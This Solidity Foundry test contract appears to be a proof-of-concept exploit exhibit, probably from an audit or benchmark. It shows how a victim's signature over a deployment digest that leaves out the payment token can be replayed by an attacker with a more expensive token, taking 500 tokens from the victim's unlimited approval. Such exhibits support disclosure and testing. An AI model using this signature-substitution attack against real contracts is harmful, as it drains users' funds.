// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_366_L02_r1 is ExhibitHarness {
    MockERC20 internal token2;
    address internal victim;
    address internal attacker;
    uint256 internal constant VICTIM_PK = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        victim = vm.addr(VICTIM_PK);
        attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        token2 = new MockERC20();
        _measureToken(address(token2));

        _configurePayments();
        _fundAndApprove();

        bytes32 pid = keccak256("project-substitution");
        string memory proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = token2.balanceOf(victim);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), serverURL, address(token2), sig);

        uint256 afterBal = token2.balanceOf(victim);
        assertEq(beforeBal - afterBal, 500e18, "victim drained via token substitution");
    }

    function _configurePayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(token2));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setCreateAgentTokenCost(address(token2), 500e18);
    }

    function _fundAndApprove() private {
        mockToken.mint(victim, 1000e18);
        token2.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        token2.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }
}
